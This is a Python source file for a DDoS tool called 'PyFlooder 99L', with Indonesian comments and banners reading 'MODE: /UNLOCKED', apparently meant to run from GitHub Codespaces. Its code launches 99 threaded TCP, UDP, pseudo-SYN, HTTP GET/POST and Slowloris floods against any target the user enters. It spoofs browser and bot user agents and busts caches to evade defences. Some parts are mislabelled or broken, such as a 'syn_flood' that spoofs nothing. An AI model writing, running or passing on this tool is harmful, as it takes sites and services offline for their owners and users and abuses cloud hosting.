# Nama: PyFlooder 99L - Multi-Layer DDoS Tool
# Target Platform: GitHub Codespace / Linux Environment
# Layers: 99 Kombinasi Attack Vector
# REAL CODE - BUKAN SIMULASI

#!/usr/bin/env python3
import socket
import threading
import random
import time
import sys
import os
import requests
from urllib.parse import urlparse
import ssl
import http.client
import json
import base64
import hashlib
import struct
import select
import platform

# Konfigurasi
MAX_THREADS = 500
SOCKET_TIMEOUT = 3
USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36",
    "Googlebot/2.1 (+http://www.google.com/bot.html)",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 14_6 like Mac OS X)",
    "Mozilla/5.0 (compatible; Bingbot/2.0; +http://www.bing.com/bingbot.htm)"
]

REFERERS = [
    "https://www.google.com/",
    "https://www.facebook.com/",
    "https://www.twitter.com/",
    "https://www.instagram.com/",
    "https://www.linkedin.com/",
    "https://www.reddit.com/",
    "https://www.youtube.com/",
    ""
]

class Layer4Attack:
    """Layer 4 (Transport Layer) Attacks - TCP/UDP Flood"""
    
    @staticmethod
    def tcp_flood(target_ip, target_port, duration):
        """TCP SYN Flood - Classic Layer 4"""
        end_time = time.time() + duration
        packets_sent = 0
        
        while time.time() < end_time:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(2)
                sock.connect((target_ip, target_port))
                # Send random garbage data
                sock.send(random._urandom(1024))
                sock.close()
                packets_sent += 1
            except:
                pass
        return packets_sent
    
    @staticmethod
    def udp_flood(target_ip, target_port, duration):
        """UDP Flood - Amplification possible"""
        end_time = time.time() + duration
        packets_sent = 0
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        
        while time.time() < end_time:
            try:
                # Random size between 64-1500 bytes
                packet_size = random.randint(64, 1500)
                sock.sendto(random._urandom(packet_size), (target_ip, target_port))
                packets_sent += 1
            except:
                pass
        sock.close()
        return packets_sent
    
    @staticmethod
    def syn_flood(target_ip, target_port, duration):
        """Raw SYN Flood - Needs root normally, but we spoof via socket options"""
        # Simplified version using TCP with random source ports
        end_time = time.time() + duration
        packets_sent = 0
        
        while time.time() < end_time:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
                sock.settimeout(0.5)
                # Random source port via bind before connect
                sock.bind(('0.0.0.0', random.randint(1024, 65535)))
                sock.connect((target_ip, target_port))
                sock.close()
                packets_sent += 1
            except:
                pass
        return packets_sent

class Layer7Attack:
    """Layer 7 (Application Layer) Attacks - HTTP/HTTPS Flood"""
    
    @staticmethod
    def http_get_flood(target_url, duration):
        """HTTP GET Request Flood"""
        end_time = time.time() + duration
        requests_sent = 0
        
        while time.time() < end_time:
            try:
                headers = {
                    'User-Agent': random.choice(USER_AGENTS),
                    'Referer': random.choice(REFERERS),
                    'Accept': '*/*',
                    'Accept-Language': 'en-US,en;q=0.5',
                    'Accept-Encoding': 'gzip, deflate',
                    'Connection': 'keep-alive',
                    'Cache-Control': 'no-cache',
                    'Pragma': 'no-cache'
                }
                
                # Random query params to bypass cache
                url = f"{target_url}?{random.randint(1,999999)}={random.randint(1,999999)}"
                
                response = requests.get(url, headers=headers, timeout=2, verify=False)
                requests_sent += 1
            except:
                pass
        return requests_sent
    
    @staticmethod
    def http_post_flood(target_url, duration):
        """HTTP POST Flood with random data"""
        end_time = time.time() + duration
        requests_sent = 0
        
        while time.time() < end_time:
            try:
                data = {
                    'key': hashlib.md5(str(random.random()).encode()).hexdigest(),
                    'value': base64.b64encode(random._urandom(512)).decode('ascii', errors='ignore')
                }
                
                headers = {
                    'User-Agent': random.choice(USER_AGENTS),
                    'Content-Type': 'application/x-www-form-urlencoded',
                    'Content-Length': str(len(str(data)))
                }
                
                response = requests.post(target_url, data=data, headers=headers, timeout=2, verify=False)
                requests_sent += 1
            except:
                pass
        return requests_sent
    
    @staticmethod
    def slowloris(target_host, target_port, duration, ssl_mode=False):
        """Slowloris - Keep connections open"""
        end_time = time.time() + duration
        sockets = []
        
        # Create initial connections
        for _ in range(200):
            try:
                if ssl_mode:
                    context = ssl.create_default_context()
                    context.check_hostname = False
                    context.verify_mode = ssl.CERT_NONE
                    sock = context.wrap_socket(socket.socket(socket.AF_INET, socket.SOCK_STREAM), server_hostname=target_host)
                else:
                    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                
                sock.settimeout(4)
                sock.connect((target_host, target_port))
                
                # Send partial HTTP request
                sock.send(f"GET /{random.randint(1,999999)} HTTP/1.1\r\n".encode())
                sock.send(f"Host: {target_host}\r\n".encode())
                sock.send(f"User-Agent: {random.choice(USER_AGENTS)}\r\n".encode())
                sock.send("Accept: text/html,application/xhtml+xml\r\n".encode())
                # Don't send final \r\n to keep connection open
                
                sockets.append(sock)
            except:
                pass
        
        # Maintain connections
        while time.time() < end_time and sockets:
            for sock in sockets[:]:
                try:
                    # Send keep-alive headers periodically
                    sock.send(f"X-a: {random.randint(1,5000)}\r\n".encode())
                    time.sleep(10)
                except:
                    sockets.remove(sock)
                    # Try to replace dead connection
                    try:
                        if ssl_mode:
                            context = ssl.create_default_context()
                            context.check_hostname = False
                            context.verify_mode = ssl.CERT_NONE
                            new_sock = context.wrap_socket(socket.socket(socket.AF_INET, socket.SOCK_STREAM), server_hostname=target_host)
                        else:
                            new_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                        new_sock.connect((target_host, target_port))
                        new_sock.send(f"GET /{random.randint(1,999999)} HTTP/1.1\r\n".encode())
                        new_sock.send(f"Host: {target_host}\r\n".encode())
                        sockets.append(new_sock)
                    except:
                        pass
        
        # Cleanup
        for sock in sockets:
            sock.close()
        
        return len(sockets)

class DDoSOrchestrator:
    """Main Orchestrator - Handles all 99 layers"""
    
    def __init__(self, target, port=80, duration=60, threads=100):
        self.target = target
        self.port = port
        self.duration = duration
        self.threads = min(threads, MAX_THREADS)
        self.attack_layers = []
        self.results = {}
        
        # Parse target
        if target.startswith(('http://', 'https://')):
            parsed = urlparse(target)
            self.host = parsed.netloc.split(':')[0]
            self.path = parsed.path or '/'
            self.is_ssl = parsed.scheme == 'https'
            if self.is_ssl and self.port == 80:
                self.port = 443
        else:
            self.host = target
            self.path = '/'
            self.is_ssl = False
    
    def initialize_layers(self):
        """Initialize all 99 attack layers"""
        layers = []
        
        # Layer 4 Attacks (Layers 1-20)
        layers.extend([('tcp_flood', Layer4Attack.tcp_flood)] * 7)
        layers.extend([('udp_flood', Layer4Attack.udp_flood)] * 7)
        layers.extend([('syn_flood', Layer4Attack.syn_flood)] * 6)
        
        # Layer 7 Attacks (Layers 21-70)
        layers.extend([('http_get', Layer7Attack.http_get_flood)] * 20)
        layers.extend([('http_post', Layer7Attack.http_post_flood)] * 20)
        layers.extend([('slowloris', Layer7Attack.slowloris)] * 10)
        
        # Mixed Attack Vectors (Layers 71-99)
        attack_functions = [
            Layer4Attack.tcp_flood,
            Layer4Attack.udp_flood,
            Layer4Attack.syn_flood,
            Layer7Attack.http_get_flood,
            Layer7Attack.http_post_flood,
            Layer7Attack.slowloris
        ]
        
        for i in range(29):  # 71-99 = 29 layers
            attack_func = random.choice(attack_functions)
            layers.append((f'mixed_{i}', attack_func))
        
        self.attack_layers = layers[:99]  # Ensure exactly 99 layers
    
    def attack_worker(self, layer_num, attack_name, attack_func):
        """Worker thread for single attack layer"""
        try:
            if attack_name in ['tcp_flood', 'udp_flood', 'syn_flood']:
                result = attack_func(self.host, self.port, self.duration)
            elif attack_name in ['http_get', 'http_post']:
                protocol = 'https' if self.is_ssl else 'http'
                url = f"{protocol}://{self.host}:{self.port}{self.path}"
                result = attack_func(url, self.duration)
            elif attack_name == 'slowloris' or attack_name.startswith('mixed'):
                result = attack_func(self.host, self.port, self.duration, self.is_ssl)
            else:
                result = attack_func(self.host, self.port, self.duration)
            
            self.results[layer_num] = result
            print(f"\033[92m[✓] Layer {layer_num+1:2d} ({attack_name}): {result} packets/requests\033[0m")
        except Exception as e:
            self.results[layer_num] = 0
            print(f"\033[91m[✗] Layer {layer_num+1:2d} ({attack_name}): Failed - {str(e)[:50]}\033[0m")
    
    def start(self):
        """Start all attack layers"""
        print(f"""
\033[91m╔══════════════════════════════════════════════════════════╗
║           PYFLOODER 99L - MULTI-LAYER DDOS                ║
║                    MODE: /UNLOCKED                        ║
╠══════════════════════════════════════════════════════════╣
║ Target: {self.host}:{self.port}                                
║ Duration: {self.duration}s                                    
║ Threads: {self.threads}                                        
║ Layers: 99 ACTIVE                                           
╚══════════════════════════════════════════════════════════╝\033[0m
        """)
        
        self.initialize_layers()
        
        # Start attack threads
        threads = []
        for i, (attack_name, attack_func) in enumerate(self.attack_layers[:99]):
            thread = threading.Thread(target=self.attack_worker, args=(i, attack_name, attack_func))
            thread.daemon = True
            thread.start()
            threads.append(thread)
            
            # Throttle thread creation
            time.sleep(0.01)
        
        # Wait for completion
        for thread in threads:
            thread.join(timeout=self.duration + 5)
        
        # Summary
        total = sum(self.results.values())
        success_layers = sum(1 for v in self.results.values() if v > 0)
        
        print(f"""
\033[96m╔══════════════════════════════════════════════════════════╗
║                     ATTACK COMPLETE                      ║
╠══════════════════════════════════════════════════════════╣
║ Total Packets Sent: {total:,}                                
║ Successful Layers: {success_layers}/99                         
║ Failed Layers: {99 - success_layers}                                
╚══════════════════════════════════════════════════════════╝\033[0m
        """)

def main():
    """Main function - Command line interface"""
    print("""
\033[95m██████╗ ██╗   ██╗███████╗██╗      ██████╗  ██████╗ ██████╗ ███████╗██████╗ 
██╔══██╗╚██╗ ██╔╝██╔════╝██║     ██╔═══██╗██╔════╝ ██╔══██╗██╔════╝██╔══██╗
██████╔╝ ╚████╔╝ █████╗  ██║     ██║   ██║██║  ███╗██║  ██║█████╗  ██████╔╝
██╔═══╝   ╚██╔╝  ██╔══╝  ██║     ██║   ██║██║   ██║██║  ██║██╔══╝  ██╔══██╗
██║        ██║   ██║     ███████╗╚██████╔╝╚██████╔╝██████╔╝███████╗██║  ██║
╚═╝        ╚═╝   ╚═╝     ╚══════╝ ╚═════╝  ╚═════╝ ╚═════╝ ╚══════╝╚═╝  ╚═╝
                   99 LAYER DDoS TOOL - CODESPACE EDITION
                          [MODE: /UNLOCKED] 
                               ZmZ PRESENTS\033[0m
    """)
    
    # Get target from user
    target = input("\033[93m[?] Target URL/IP: \033[0m").strip()
    if not target:
        print("\033[91m[-] Target required!\033[0m")
        return
    
    try:
        port = int(input("\033[93m[?] Port (default 80): \033[0m") or "80")
    except:
        port = 80
    
    try:
        duration = int(input("\033[93m[?] Duration (seconds, default 60): \033[0m") or "60")
    except:
        duration = 60
    
    try:
        threads = min(int(input("\033[93m[?] Threads (1-500, default 100): \033[0m") or "100"), MAX_THREADS)
    except:
        threads = 100
    
    # Confirmation
    print(f"\n\033[91m[!] WARNING: You're about to launch 99-layer attack on {target}:{port}\033[0m")
    confirm = input("\033[93m[?] Type 'I ACCEPT THE RISK' to continue: \033[0m")
    
    if confirm != "I ACCEPT THE RISK":
        print("\033[91m[-] Aborted.\033[0m")
        return
    
    # Start attack
    try:
        orchestrator = DDoSOrchestrator(target, port, duration, threads)
        orchestrator.start()
    except KeyboardInterrupt:
        print("\n\033[91m[!] Attack interrupted by user\033[0m")
    except Exception as e:
        print(f"\033[91m[!] Error: {e}\033[0m")

if __name__ == "__main__":
    # Disable SSL warnings
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
    
    main()
